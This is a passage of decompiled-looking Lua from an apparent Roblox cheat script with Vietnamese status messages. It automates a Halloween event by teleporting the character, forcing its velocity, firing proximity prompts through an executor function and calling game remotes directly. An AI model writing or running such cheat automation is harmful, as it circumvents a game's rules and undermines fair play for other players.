	for _, v9 in v3, v4, v5 do
		local v10 = v
		local v11 = v2
		local v12 = n
		local v13 = v6
		local v14 = v10
		local v15 = v11
		local v16 = tbl19.MonsterScore(v9, v15, v14)

		if v16 then
			local v17 = v13
			local v18 = v12

			v = v14
			v2 = v15
			local v22 = v17
			local v23 = v16
			local v24 = v18

			if v23 > v24 then
				n = v23
				v6 = v9
			else
				local v29 = v22
				n = v24
				v6 = v29
			end
		else
			local v17 = v12
			local v18 = v13
			v = v14
			v2 = v15
			n = v17
			v6 = v18
		end
	end

	return v6
end

tbl19.Fighting = function(arg, arg2)
	if not tbl19.On("AutoHalloweenMonsters") then
		return false
	end

	if not arg.Parent then
		return false
	end

	if arg:GetAttribute("KilledBy") ~= nil then
		return false
	end

	if os.clock() - arg2 > 15 then
		return false
	end

	if not tbl6.Alive() then
		return false
	end

	if not tbl19.Inside() then
		return false
	end

	if tbl19.NightIn() < 4 then
		return false
	end

	if tbl19.On("AutoHalloweenEggs") and tbl19.Egg(false) then
		return false
	end

	if not tbl.HalloweenKS then
		return true
	end

	if tbl19.Finisher(arg) then
		return true
	end
	local flag = tbl19.Monster()

	if flag then
		flag = flag ~= arg and tbl19.Finisher(flag)
	end

	return not flag
end

tbl19.Hunt = function()
	if tbl19.Inside() then
		if tbl19.Tool("IsBat", true) then
			local v = tbl19.Monster()

			if v then
				local now = os.clock()

				while tbl19.Fighting(v, now) do
					local v2, v3 = tbl19.Health(v)
					local v4 = tbl19.Finisher(v)
					local note = tbl19.Note
					local format = string.format
					local str = v4 and "Cướp mạng" or "Đánh"
					local str2 = tostring(v:GetAttribute("MonsterSize") or v.Name)
					local v5 = tostring
					local v6 = v2
					local v7, v8, v9, v10, str3

					if v6 then
						v7 = v3
						v8 = str
						v9 = str2
						v10 = v5
						str3 = v6
					else
						v7 = v3
						v8 = str
						v9 = str2
						v10 = v5
						str3 = "?"
					end

					local v11 = v10(str3)
					local v12 = tostring
					local v13 = v7
					local v14, v15, v16, v17, str4

					if v13 then
						v14 = v8
						v15 = v9
						v16 = v11
						v17 = v12
						str4 = v13
					else
						v14 = v8
						v15 = v9
						v16 = v11
						v17 = v12
						str4 = "?"
					end

					note("AutoHalloweenMonsters", format("%s %s %s/%s", v14, v15, v16, v17(str4)))
					tbl19.Near(v:GetPivot().Position, 7)
					local swing = tbl19.Swing
					local v18 = v4
					local v19, n

					if v18 then
						v19 = swing
						n = 0.2
					else
						v19 = swing
						n = v18
					end

					n = n or 0.6
					v19(n)
					task.wait(0.1)
				end

				if tostring(v:GetAttribute("KilledBy")) ~= tostring(Players.LocalPlayer.UserId) then
					return
				end

				tbl19.Kills = tbl19.Kills + 1
				tbl2.Count("HalloweenKills")
				return
			end

			tbl19.Note("AutoHalloweenMonsters", "Đang chờ quái")
			task.wait(0.5)
			return
		end

		tbl19.Note("AutoHalloweenMonsters", "Cần có gậy để đánh quái")
		tbl19.Until.Hunt = os.clock() + 15
		return
	end

	tbl19.Enter()
end

tbl19.NightIn = function()
	if Workspace:GetAttribute("Event_AdminAbuse") == true then
		return math.huge
	end
	local AreaEggCycle = tbl4.Require("Shared.Util.AreaEggCycle")

	if type(AreaEggCycle) ~= "table" then
		return math.huge
	end

	local serverTimeNow = Workspace:GetServerTimeNow()
	local ok, result = pcall(AreaEggCycle.IsNightPhase, serverTimeNow)

	if ok and result then
		return 0
	end

	local ok2, result2 = pcall(AreaEggCycle.NightStartTime, serverTimeNow)
	local huge

	if ok2 then
		local v = serverTimeNow
		local v2 = result2

		if tonumber(v2) then
			huge = math.max(v2 - v, 0) or math.huge
		else
			huge = math.huge
			return huge
		end
	else
		huge = math.huge
		return huge
	end

	return huge
end

tbl19.TripTime = function(arg)
	local v = tbl19.Safe()
	v = v and tbl19.Inner(v, arg)

	if not v then
		return 2
	end

	local n

	if tbl.HalloweenDropHop then
		n = 600
	else
		n = tbl6.WalkSpeed() * 1.5
	end

	return 2 + (v - arg).Magnitude / n
end

tbl19.EggInfo = function(arg, arg2, arg3, arg4)
	if not arg:IsA("Model") then
		return nil
	end

	local attribute = arg:GetAttribute("HalloweenEggUid")

	if not attribute then
		return nil
	end

	local v = tbl19.Losses[attribute]

	if v and v >= 3 then
		return nil
	end

	if (tbl19.Skip[attribute] or 0) > os.clock() then
		return nil
	end

	if not tbl19.Pickable(arg) then
		return nil
	end

	local position = arg:GetPivot().Position
	local num = tonumber(arg:GetAttribute("Zone")) or tbl19.ZoneOf(position)
	local halloweenRoyal = tbl.HalloweenRoyal

	if halloweenRoyal then
		halloweenRoyal = string.find(tostring(arg:GetAttribute("PreparedSourceName") or ""), "Royal", 1, true) ~= nil
	end

	if arg4 then
		if not halloweenRoyal then
			return nil
		end
	elseif not halloweenRoyal then
		if num > (tonumber(tbl.HalloweenMaxZone) or 3) then
			return nil
		end
	end

	local n = (position - arg2.Position).Magnitude / 2000
	local n2 = tbl19.TripTime(position) + n
	if n2 + 1 > arg3 then
		return nil
	end
	local v2 = num
	local v3 = halloweenRoyal
	local v4 = n2
	local v5 = v2
	local n3 = tbl19.EggTokens[v5] or 25
	local tbl26 = { Egg = arg, Uid = attribute, Zone = v5, Royal = v3 }
	local v6, v7, v8, n4

	if v3 then
		v6 = v4
		v7 = n3
		v8 = tbl26
		n4 = 1000000
	else
		v6 = v4
		v7 = n3
		v8 = tbl26
		n4 = 0
	end

	v8.Score = n4 + v7 / v6
	return v8
end

tbl19.Pickable = function(arg)
	if arg:GetAttribute("HalloweenEggCanPickUp") == false then
		return false
	end
	local stealPrompt = arg:FindFirstChild("StealPrompt", true)

	if stealPrompt and stealPrompt:IsA("ProximityPrompt") then
		return stealPrompt.Enabled
	end

	return arg:GetAttribute("HalloweenEggCanPickUp") == true
end

tbl19.PromptOf = function(arg)
	local stealPrompt = arg:FindFirstChild("StealPrompt", true)

	if stealPrompt and stealPrompt:IsA("ProximityPrompt") then
		return stealPrompt
	end

	local position = arg:GetPivot().Position
	local v, v2, v3 = ipairs(Workspace:GetChildren())
	local v4 = nil
	local n = 7

	for _, v7 in v, v2, v3 do
		local flag = v7.Name == "SmartPromptPart"
		local isBasePart, v8, v9, v10, v11

		if flag then
			isBasePart = v7:IsA("BasePart")
		else
			isBasePart = flag
		end

		isBasePart = isBasePart and v7:FindFirstChild("CarryHalloweenEgg")
		local isProximityPrompt, v12, v13, v14, v15

		if isBasePart then
			isProximityPrompt = isBasePart:IsA("ProximityPrompt")
		else
			isProximityPrompt = isBasePart
		end

		isProximityPrompt = isProximityPrompt and isBasePart.Enabled and (v7.Position - position).Magnitude

		if isProximityPrompt and isProximityPrompt < n then
			local v16 = isProximityPrompt

			v4 = isBasePart
			n = v16
		end
	end

	return v4
end

tbl19.Egg = function(arg)
	local worldEggs = tbl19.Map()
	worldEggs = worldEggs and worldEggs:FindFirstChild("WorldEggs")
	local v = tbl6.Root()

	if not worldEggs then
		return nil
	end

	if not v then
		return nil
	end

	local v2 = tbl19.NightIn()
	local v3, v4, v5 = ipairs(worldEggs:GetChildren())
	local v6 = v
	local v7 = v2
	local v8 = nil

	for _, v11 in v3, v4, v5 do
		local v12 = v6
		local v13 = v7
		local v14 = v8
		local v15 = v12
		local v16 = v13
		local v17 = tbl19.EggInfo(v11, v15, v16, arg)

		if v17 then
			local v18 = v14

			v6 = v15
			v7 = v16
			v8 = v17
			local v22 = v18

			if v22 and not (v8.Score > v22.Score) then
				v8 = v22
			end
		else
			local v18 = v14
			v6 = v15
			v7 = v16
			v8 = v18
		end
	end

	return v8
end

tbl19.EggLive = function(arg)
	if tbl19.Full() then
		return false
	end
	local worldEggs = tbl19.Map()
	worldEggs = worldEggs and worldEggs:FindFirstChild("WorldEggs")

	if not tbl19.Inside() then
		if not worldEggs then
			return not arg
		end

		if #worldEggs:GetChildren() == 0 then
			return not arg
		end
	end

	return tbl19.Egg(arg) ~= nil
end

tbl19.EggByUid = function(arg)
	local worldEggs = tbl19.Map()
	worldEggs = worldEggs and worldEggs:FindFirstChild("WorldEggs")
	local v = ipairs
	local v2, tbl26

	if worldEggs then
		local children = worldEggs:GetChildren()

		if children then
			v2 = v
			tbl26 = children
		else
			v2 = v
			tbl26 = {}
		end
	else
		v2 = v
		tbl26 = {}
	end

	for _, v3 in v2(tbl26) do
		if v3:GetAttribute("HalloweenEggUid") == arg then
			return v3
		end
	end

	return nil
end

tbl19.Grab = function(arg, arg2)
	local now = os.clock()

	while os.clock() - now < arg2 do
		if tbl19.Carrying() then
			return true
		end

		if not arg.Parent then
			return false
		end

		if not tbl19.Pickable(arg) then
			return false
		end

		if not tbl7.HoldAt(CFrame.new(arg:GetPivot().Position + Vector3.new(0, 3, 3)), 0.05) then
			return false
		end

		local v = tbl19.PromptOf(arg)

		if v then
			pcall(fireproximityprompt, v)
		end

		task.wait(0.1)
		continue
	end

	return tbl19.Carrying()
end

tbl19.Regrab = function(arg)
	local v = tbl19.EggByUid(arg)
	if v then
		return tbl19.Grab(v, 1.5)
	end
	return false
end

tbl19.HopHome = function(D, o, E)
	local i, A, c, t, L, h, r, b =
		Players.LocalPlayer,
		tbl7.Token,
		os.clock(),
		math.clamp(math.floor(tonumber(tbl.HalloweenDrops) or 2), 1, 5),
		math.clamp(tonumber(tbl.HalloweenHopStep) or 100, 40, 200),
		math.clamp(tonumber(tbl.HalloweenDropSettle) or 0.3, 0.1, 1),
		0,
		0
	while true do
		local V = os.clock() - c < 30 and A == tbl7.Token
		if not V then
			break
		end
		if i:GetAttribute("HalloweenDelivered") ~= E then
			return true
		end
		if tbl19.LostAt > c then
			return false
		end
		if tbl6.Alive() then
			if not (tbl19.Inside()) then
				return false
			end
		else
			return false
		end
		if not (tbl19.Carrying()) and not (tbl19.Regrab(o)) then
			return false
		end
		V = tbl6.Root()
		if not V then
			return false
		end
		local M = (D - V.Position) * Vector3.new(1, 0, 1)
		local A = M.Magnitude > 1 and V.Position + M.Unit * math.min(L, M.Magnitude) or D
		local c = CFrame.new(A.X, D.Y, A.Z)
		if not (tbl7.HoldAt(c, 0.06)) then
			return false
		end
		V = tbl6.Root()
		if V and (V.Position - c.Position).Magnitude > 20 then
			A = r + 1
			if A >= 3 then
				return false
			end
			r = A
		end
		b += 1
		if M.Magnitude <= 5 then
			tbl7.HoldAt(CFrame.new(D), 0.2)
		else
			if not tbl19.DropBroken and b >= t and tbl19.Clear(c.Position, D.Y) then
				tbl7.HoldAt(c, h)
				tbl3.Invoke("RF/HalloweenDimension/AskDropEgg", 3)
				task.wait(0.1)
				A = tbl19.EggByUid(o)
				if A and (A:GetPivot().Position - c.Position).Magnitude > 30 then
					tbl19.DropBroken = true
					tbl2.Log(
						"WARN",
						"Halloween: tr\225\187\169ng th\225\186\163 b\225\187\139 tr\225\186\163 v\225\187\129 ch\225\187\151 c\197\169, chuy\225\187\131n sang hop kh\195\180ng th\225\186\163"
					)
				end
				b = 0
			end
		end
	end
	return i:GetAttribute("HalloweenDelivered") ~= E
end
tbl19.RunHome = function(D, N)
	local o = Players.LocalPlayer
	local V = tbl6.Root()
	if not V then
		return false
	end
	local E, i, A, c, t =
		tbl7.Token,
		tbl6.WalkSpeed() * math.clamp(tonumber(tbl.HalloweenRunSpeed) or 1.5, 1, 1.5),
		tbl19.Cruise(V.Position, D),
		(tbl19.Ground(D) or D.Y - 3) + 4,
		os.clock()
	local a
	while true do
		local L = os.clock() - t < 40 and E == tbl7.Token
		if not L then
			break
		end
		V = tbl6.Root()
		if V then
			if not (tbl6.Alive()) then
				break
			end
		else
			break
		end
		if o:GetAttribute("HalloweenDelivered") ~= N then
			break
		elseif not (tbl19.Carrying()) then
			break
		end
		L = (D - V.Position) * Vector3.new(1, 0, 1)
		if L.Magnitude < 6 then
			break
		end
		if (V.AssemblyLinearVelocity * Vector3.new(1, 0, 1)).Magnitude < 40 then
			local D
			if os.clock() - t > 0.6 then
				D = a or os.clock()
				if os.clock() - D > 0.3 then
					local M = A + 15
					D = nil
					a, A = D, M
				else
					a = D
				end
			else
				D = nil
				a = D
			end
		else
			local D
			a = D
		end
		local D = L.Magnitude < 25
		local M, a = D and c or A, if D then not D else V.Position.Y < A - 8
		D = L.Unit * (a and i * 0.25 or math.min(i, L.Magnitude / 0.1))
		L = Vector3.new(D.X, math.clamp((M - V.Position.Y) / 0.1, -i, i), D.Z)
		V.AssemblyLinearVelocity = L.Magnitude > i and L.Unit * i or L
		RunService.Heartbeat:Wait()
	end
	V = tbl6.Root()
	if V then
		V.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
	end
	c = tbl19.Wait
	return c(2, function()
		return o:GetAttribute("HalloweenDelivered") ~= N
	end)
end

tbl19.Deliver = function()
	local v = tbl19.Safe()
	local v2 = tbl6.Root()
	v = v and v2 and tbl19.Inner(v, v2.Position)

	if v then
		local attribute = Players.LocalPlayer:GetAttribute("HalloweenDelivered")
		local carryUid = tbl19.CarryUid
		local v3

		if tbl.HalloweenDropHop then
			if tbl19.DropBroken then
				tbl19.Note("AutoHalloweenEggs", "Đang chạy trứng về")
				if tbl19.RunHome(v, attribute) then
					tbl19.Note("AutoHalloweenEggs", "Đã giao " .. tbl19.Delivered .. " trứng")
					return true
				end
				v3 = carryUid
			elseif carryUid then
				if (tbl19.Losses[carryUid] or 0) < 2 then
					tbl19.Note("AutoHalloweenEggs", "Đang mang trứng về nhanh")
					tbl19.Hopping = true
					tbl7.Swap()
					local flag = tbl7.Shielded(tbl19.HopHome, v, carryUid, attribute) == true
					tbl19.Hopping = false
					if flag then
						tbl19.Note("AutoHalloweenEggs", "Đã giao " .. tbl19.Delivered .. " trứng")
						return true
					end
					v3 = carryUid
				else
					tbl19.Note("AutoHalloweenEggs", "Đang chạy trứng về")
					if tbl19.RunHome(v, attribute) then
						tbl19.Note("AutoHalloweenEggs", "Đã giao " .. tbl19.Delivered .. " trứng")
						return true
					end
					v3 = carryUid
				end
			else
				tbl19.Note("AutoHalloweenEggs", "Đang chạy trứng về")
				if tbl19.RunHome(v, attribute) then
					tbl19.Note("AutoHalloweenEggs", "Đã giao " .. tbl19.Delivered .. " trứng")
					return true
				end
				v3 = carryUid
			end
		else
			tbl19.Note("AutoHalloweenEggs", "Đang chạy trứng về")
			if tbl19.RunHome(v, attribute) then
				tbl19.Note("AutoHalloweenEggs", "Đã giao " .. tbl19.Delivered .. " trứng")
				return true
			end
			v3 = carryUid
		end

		if v3 then
			tbl19.Losses[v3] = (tbl19.Losses[v3] or 0) + 1
		end

		tbl19.Note("AutoHalloweenEggs", "Giao hụt, thử cách khác")
		return false
	end

	tbl19.Note("AutoHalloweenEggs", "Không thấy vùng an toàn")
	task.wait(1)
	return false
end

tbl19.EggStep = function(arg)
	if tbl19.Inside() then
		if tbl19.Carrying() then
			tbl19.Deliver()
			return
		end
		local v = tbl19.Egg(arg)

		if v then
			local note = tbl19.Note
			local str

			if v.Royal then
				str = "Đang lấy Royal Mimic"
			else
				str = "Đang lấy trứng vùng " .. v.Zone
			end

			note("AutoHalloweenEggs", str)
			tbl19.CarryUid = v.Uid
			if tbl19.Grab(v.Egg, 2.5) then
				tbl19.Deliver()
				return
			end
			tbl19.CarryUid = nil
			tbl19.Skip[v.Uid] = os.clock() + 20
			tbl19.Note("AutoHalloweenEggs", "Lấy hụt, đổi trứng khác")
			return
		end

		tbl19.Note("AutoHalloweenEggs", "Chưa có trứng hợp lọc")
		task.wait(0.3)
		return
	end

	tbl19.Enter()
end

tbl19.CampSpot = function()
	local eggSpawns = tbl19.Map()
	eggSpawns = eggSpawns and eggSpawns:FindFirstChild("EggSpawns")

	if not eggSpawns then
		return nil
	end

	local n

	if tbl.HalloweenRoyal then
		n = 3
	else
		n = math.clamp(math.floor(tonumber(tbl.HalloweenMaxZone) or 3), 1, 3)
	end

	local v, v2, v3 = ipairs(eggSpawns:GetChildren())
	local v4 = n
	local vector = Vector3.zero
	local n2 = 0

	for _, v5 in v, v2, v3 do
		if v5:IsA("BasePart") and tonumber(v5:GetAttribute("Zone")) == v4 then
			vector += v5.Position
			n2 += 1
		end
	end

	local v5 = vector
	local v6 = n2
	if v6 == 0 then
		return nil
	end
	return v5 / v6 + Vector3.new(0, 3, 0)
end

tbl19.Camp = function()
	if tbl19.Inside() then
		local v = tbl19.CampSpot()
		local v2 = tbl6.Root()

		if not v then
			return
		end

		if not v2 then
			return
		end

		tbl19.Note("AutoHalloweenEggs", "Chờ đợt trứng mới")

		if (v2.Position - v).Magnitude > 20 then
			tbl19.Go(v)
		end

		tbl19.Wait(3, function()
			return tbl19.Carrying() or tbl19.Egg(false) ~= nil or tbl19.NightIn() < 4
		end)

		return
	end

	tbl19.Enter()
end

tbl19.Shelter = function()
	local v = tbl19.Safe()

	if v then
		local now = os.clock()
		tbl19.Note("AutoHalloweenStack", "Trời tối, trú trong vùng an toàn")

		while os.clock() - now < 16 do
			if tbl19.Inside() then
				if tbl19.NightIn() < 4 then
					local v2 = v
					local v3 = now
					local v4 = v2
					local v5 = tbl6.Root()

					if not v5 then
						return
					end

					if tbl19.InBox(v4, v5.Position) then
						local v6 = v3
						v = v4
						now = v6
					else
						local v6 = v3
						v = v4
						now = v6
						tbl19.Go(tbl19.Inner(v, v5.Position))
					end

					task.wait(0.3)
					continue
				end

				break
			end

			break
		end

		return
	end
end

tbl19.PumpkinLive = function()
	if Workspace:GetAttribute("HalloweenWorldEvent") ~= "PumpkinMoon" then
		return false
	end

	local num = tonumber(Workspace:GetAttribute("HalloweenWorldEventEndsAt"))
	local flag = not num
	local flag2

	if num then
		flag2 = Workspace:GetServerTimeNow() < num
	else
		flag2 = flag
	end

	return flag2
end

tbl19.Pumpkin = function(arg)
	local runawayPumpkins = arg:FindFirstChild("RunawayPumpkins")
	local v = tbl6.Root()

	if not runawayPumpkins then
		return nil
	end

	if not v then
		return nil
	end

	local v2, v3, v4 = ipairs(runawayPumpkins:GetChildren())
	local v5 = v
	local huge = math.huge
	local v6 = nil

	for _, v9 in v2, v3, v4 do
		local isModel = v9:IsA("Model")
		local magnitude, v10, v11, v12, v13

		if isModel then
			local position = v5.Position

			magnitude = (v9:GetPivot().Position - position).Magnitude
		else
			magnitude = isModel
		end

		if magnitude and magnitude < huge then
			huge = magnitude
			v6 = v9
		end
	end

	return v6
end

tbl19.Deposit = function(arg)
	local altar = arg:FindFirstChild("Altar", true)
	altar = altar and altar:FindFirstChild("PumpkinDeposit", true)

	if altar and altar:IsA("BasePart") then
		if altar:GetAttribute("Open") == true then
			tbl19.Note("AutoPumpkinMoon", "Đang nộp bí ngô")
			local now = os.clock()

			while os.clock() - now < 3 do
				if Players.LocalPlayer:GetAttribute("HalloweenPumpkinCarrying") == true then
					local v = altar
					local v2 = now
					local v3 = v

					if not tbl7.HoldAt(CFrame.new(v3.Position + Vector3.new(0, 4, 0)), 0.1) then
						return
					end

					local v4 = v2
					altar = v3
					now = v4
					continue
				end

				break
			end

			if Players.LocalPlayer:GetAttribute("HalloweenPumpkinCarrying") == true then
				return
			end
			tbl19.Pumpkins = tbl19.Pumpkins + 1
			tbl2.Count("Pumpkins")
			return
		end

		tbl19.Note("AutoPumpkinMoon", "Chờ bàn thờ mở")
		task.wait(0.3)
		return
	end

	tbl19.Note("AutoPumpkinMoon", "Không thấy bàn thờ")
	task.wait(1)
end

tbl19.Catch = function(arg)
	local v = tbl19.Pumpkin(arg)

	if v then
		tbl19.Note("AutoPumpkinMoon", "Đang bắt bí ngô (" .. tbl19.Pumpkins .. " đã nộp)")
		local v2 = v
		local proximityPrompt = v:FindFirstChildWhichIsA("ProximityPrompt", true)
		local now = os.clock()
		local v3 = proximityPrompt

		while v2.Parent do
			local v4 = v2
			local v5 = now
			local v6 = v3
			local v7 = v4

			if os.clock() - v5 < 2 then
				if Players.LocalPlayer:GetAttribute("HalloweenPumpkinCarrying") == true then
					break
				end
				local v8 = v5
				local v9 = v7
				local v10 = v6
				now = v8
				local v11 = v10

				if not tbl7.HoldAt(CFrame.new(v9:GetPivot().Position + Vector3.new(0, 2, 0)), 0.05) then
					return
				end

				local v12 = v11
				local v13 = v9
				local v14 = v12

				if v14 then
					pcall(fireproximityprompt, v14)
					local v15 = v13
					v3 = v14
					v2 = v15
				else
					local v15 = v13
					v3 = v14
					v2 = v15
				end

				continue
			end

			break
		end

		return
	end

	tbl19.Note("AutoPumpkinMoon", "Hết bí ngô")
	task.wait(0.5)
end

tbl19.PumpkinRun = function()
	if tbl19.Inside() then
		local now = os.clock()

		while os.clock() - now < 40 do
			if tbl19.On("AutoPumpkinMoon") then
				if tbl19.PumpkinLive() then
					if tbl19.Inside() then
						if tbl6.Alive() then
							local v = tbl19.Map()

							if not v then
								return
							end

							if Players.LocalPlayer:GetAttribute("HalloweenPumpkinCarrying") == true then
								tbl19.Deposit(v)
							else
								tbl19.Catch(v)
							end

							continue
						end

						break
					end

					break
				end

				break
			end

			break
		end

		return
	end

	tbl19.Enter()
end

tbl19.Marker = function(arg)
	local ghostDogQuest = tbl19.Map()
	ghostDogQuest = ghostDogQuest and ghostDogQuest:FindFirstChild("GhostDogQuest")
	ghostDogQuest = ghostDogQuest and ghostDogQuest:FindFirstChild("Markers")
	ghostDogQuest = ghostDogQuest and ghostDogQuest:FindFirstChild(arg)
	return ghostDogQuest and tbl19.Pos(ghostDogQuest)
end

tbl19.Dog = function()
	local ghostDogQuest = tbl5.Get().GhostDogQuest
	if type(ghostDogQuest) == "table" then
		return tonumber(ghostDogQuest.Stage) or 0, ghostDogQuest
	end
	return 0, {}
end

tbl19.Talk = function(arg, arg2)
	local v = tbl19.Marker(arg2)

	if v then
		tbl19.Go(v + Vector3.new(0, 3, 0))
		task.wait(0.3)
	end

	local Talk, v2, v3 = tbl3.Invoke("RF/GhostDogQuest/Talk", 8, arg)
	local v4 = tbl19
	local v5 = tostring
	local v6, v7, v8, str

	if v3 then
		local v9 = v2
		local v10 = v3
		v6 = v4
		v7 = v5
		v8 = v9
		str = v10
	else
		local v9 = v2
		v6 = v4
		v7 = v5
		v8 = v9
		str = v8 or "không phản hồi"
	end

	v6.DogNote = v7(str)
	task.wait(1)
	return Talk and v8
end

tbl19.Collect = function(arg)
	local artifacts

	if type(arg.Artifacts) == "table" then
		artifacts = arg.Artifacts or {}
	else
		artifacts = {}
	end

	local v, v2, v3 = ipairs(tbl19.Artifacts)

	for _, v6 in v, v2, v3 do
		local flag = artifacts[v6] ~= true
		local v7, v8, v9, v10, v11

		if flag then
			v7 = tbl19.Marker("Artifact_" .. v6)
		else
			v7 = flag
		end

		if v7 then
			tbl19.Note("AutoGhostDog", "Nhặt kỷ vật " .. v6)
			tbl19.Go(v7 + Vector3.new(0, 3, 0))
			task.wait(0.3)
			tbl3.Invoke("RF/GhostDogQuest/Collect", 8, v6)
			task.wait(0.5)
		end
	end

	tbl19.Note("AutoGhostDog", "Mang kỷ vật về cho chó")
	tbl19.Talk("Dog", "DogSpot")
end

tbl19.Ride = function(arg, arg2)
	local GhostDogQuest = tbl4.Require("Data.GhostDogQuest")
	local v = tbl6.Root()

	if v then
		local v2 = GhostDogQuest
		local v3 = v
		local v4 = v2

		if type(v4) ~= "table" then
			return
		end

		if type(v4.ChaseFrame) ~= "function" then
			return
		end

		local ok, result = pcall(v4.ChaseFrame, arg, arg2)

		if not ok then
			return
		end

		local v5 = result

		if typeof(v5) ~= "CFrame" then
			return
		end

		v3.CFrame = v5
		v3.AssemblyLinearVelocity = Vector3.zero
		return
	end
end

tbl19.DogCast = function()
	local GhostDogRod = tbl19.Tool("GhostDogRod", true)

	if GhostDogRod then
		local CastSpot = tbl19.Marker("CastSpot")
		local CastTarget = tbl19.Marker("CastTarget")

		if not CastSpot then
			return
		end

		if not CastTarget then
			return
		end

		local n = CastSpot + Vector3.new(0, 3, 0)
		tbl19.Note("AutoGhostDog", "Thả câu tìm chó")
		tbl19.Go(n)
		tbl19.Equip(GhostDogRod)
		local v = tbl6.Root()

		if not v then
			return
		end

		v.CFrame = CFrame.lookAt(n, Vector3.new(CastTarget.X, n.Y, CastTarget.Z))
		task.wait(0.5)
		local Cast, v2, v3 = tbl3.Invoke("RF/GhostDogQuest/Cast", 10)

		if type(v2) == "number" then
			task.wait(5)
			tbl3.Invoke("RF/GhostDogQuest/Dive", 10)
			tbl19.DogChase = { Slot = v2, Step = "Chase", At = os.clock() }
			return
		end

		local v4 = v2
		local v5 = tbl19
		local v6 = tostring
		local v7 = v3
		local v8, v9, v10

		if v7 then
			v8 = v5
			v9 = v6
			v10 = v7
		else
			local v11 = v4
			v8 = v5
			v9 = v6
			v10 = v11
		end

		v8.DogNote = v9(v10)
		tbl19.Until.Dog = os.clock() + 4
		return
	end

	tbl19.Note("AutoGhostDog", "Xin cần câu")
	tbl19.Talk("Rod", "FishermanSpot")
end

tbl19.DogRun = function()
	local dogChase = tbl19.DogChase
	local n = tonumber(tbl4.Flag("GhostDogQuestFlags", "ChaseSpeed", 58)) or 58
	local n2 = tonumber(tbl4.Flag("GhostDogQuestFlags", "ChaseSeconds", 50)) or 50

	if dogChase.Step == "Chase" then
		local now = os.clock()

		while os.clock() - now < n2 + 2 do
			local v = dogChase
			local v2 = n
			local v3 = v

			if tbl19.On("AutoGhostDog") then
				local v4 = v2
				dogChase = v3
				n = v4

				if tbl6.Alive() then
					local floor = math.floor
					tbl19.Note(
						"AutoGhostDog",
						string.format("Đuổi theo chó %d/%ds", math.floor(os.clock() - now), floor(n2))
					)
					tbl19.Ride(dogChase.Slot, math.min((os.clock() - now) * n, n2 * n))
					RunService.Heartbeat:Wait()
					continue
				end
			else
				dogChase = v3
				break
			end

			break
		end

		dogChase.Step = "Claim"
		dogChase.At = os.clock()
		return
	end

	tbl19.Note("AutoGhostDog", "Nhận thưởng chó ma")
	local n3 = 15
	local n4 = 1
	local n5 = 0 + n4

	while true do
		local Claim, v = tbl3.Invoke("RF/GhostDogQuest/Claim", 6)

		if v then
			break
		else
			local v2 = dogChase
			tbl19.Ride(v2.Slot, n2 * n)
			task.wait(1)
			dogChase = v2

			if n5 + n4 <= n3 then
				n5 += n4
			else
				break
			end
		end
	end

	task.wait(3)
	local n6 = 3
	local n7 = 1
	local n8 = 0 + n7

	while true do
		local Surface, v = tbl3.Invoke("RF/GhostDogQuest/Surface", 6)

		if v then
			break
		else
			task.wait(1)
			if n8 + n7 <= n6 then
				n8 += n7
				continue
			end
			break
		end
	end

	tbl19.DogChase = nil
end

tbl19.DogStep = function()
	if tbl19.Inside() then
		if tbl19.DogChase then
			local at = tbl19.DogChase.At

			if os.clock() - at > 120 then
				tbl19.DogChase = nil
			end
		end

		if tbl19.DogChase then
			tbl19.DogRun()
			return
		end
		local v, v2 = tbl19.Dog()
		tbl19.Until.Dog = os.clock() + 4

		if v == 0 then
			tbl19.Note("AutoGhostDog", "Gặp chó ma")
			tbl19.Talk("Dog", "DogSpot")
		else
			local v3 = v
			local v4 = v2
			local v5 = v3

			if v5 == 1 then
				tbl19.Collect(v4)
			elseif v5 == 2 then
				tbl19.Note("AutoGhostDog", "Nói chuyện với ngư dân")
				tbl19.Talk("Fisherman", "FishermanSpot")
				tbl19.Talk("Rod", "FishermanSpot")
			else
				tbl19.DogCast()
			end
		end

		return
	end

	tbl19.DogChase = nil
	tbl19.Enter()
end

tbl19.DogReady = function()
	if not tbl19.On("AutoGhostDog") then
		return false
	end

	if tbl19.DogChase and tbl19.Inside() then
		return true
	end

	if os.clock() < (tbl19.Until.Dog or 0) then
		return false
	end

	if tbl19.Dog() >= 4 then
		return false
	end

	if tbl19.Inside() and not tbl19.Marker("DogSpot") then
		return false
	end

	return tbl19.CanInside()
end

tbl19.Spots = {
	["Tự chọn"] = "Auto",
	["Ao chiều Halloween"] = "Halloween",
	["Hang cống"] = "Sewer",
	["Ao ngoài map"] = "World",
}

tbl19.Rod = function()
	local Fishing = tbl4.Require("Shared.Util.Fishing")
	local tool = tbl19.Tool
	local v, rodAttribute

	if type(Fishing) == "table" then
		local v2 = Fishing
		v = tool
		rodAttribute = v2.RodAttribute or "GhostDogRod"
	else
		v = tool
		rodAttribute = "GhostDogRod"
		return v(rodAttribute, true)
	end

	return v(rodAttribute, true)
end

tbl19.Water = function(arg)
	local v = tbl19.Ponds[arg]

	if v and v.Parent then
		return v
	end

	if os.clock() < (tbl19.Until["Pond" .. arg] or 0) then
		return nil
	end
	tbl19.Until["Pond" .. arg] = os.clock() + 5
	local Fishing = tbl4.Require("Shared.Util.Fishing")
	local v2 = ipairs
	local getTagged = CollectionService.GetTagged
	local v3 = CollectionService
	local v4, v5, v6, str

	if type(Fishing) == "table" then
		local waterTag = Fishing.WaterTag

		if waterTag then
			v4 = v2
			v5 = getTagged
			v6 = v3
			str = waterTag
		else
			v4 = v2
			v5 = getTagged
			v6 = v3
			str = "FishingWater"
		end
	else
		v4 = v2
		v5 = getTagged
		v6 = v3
		str = "FishingWater"
	end

	local v7, v8, v9 = v4(v5(v6, str))
	local n = 0
	local v10 = nil

	for _, v13 in v7, v8, v9 do
		local isBasePart = v13:IsA("BasePart")
		local flag, v14, v15, v16, v17

		if isBasePart then
			flag = tbl9.Of(v13.Position) == arg
		else
			flag = isBasePart
		end

		flag = flag and v13.Size.X * v13.Size.Z

		if not flag then
			flag = 0
		end

		if flag > n then
			n = flag
			v10 = v13
		end
	end

	tbl19.Ponds[arg] = v10
	return v10
end

tbl19.Spot = function(arg)
	local str = arg or tbl19.Spots[tostring(tbl.FishSpot)] or "Auto"

	if str ~= "Auto" then
		return str
	end

	local v = tbl9.Where()
	if tbl19.Water(v) then
		return v
	end

	if tbl19.CanInside() then
		return "Halloween"
	end
	return "Sewer"
end

tbl19.Reach = function(arg)
	if tbl9.Where() == arg then
		return true
	end

	if tbl11.Carrying then
		return false
	end

	if tbl19.Carrying() then
		return false
	end

	if arg == "Halloween" then
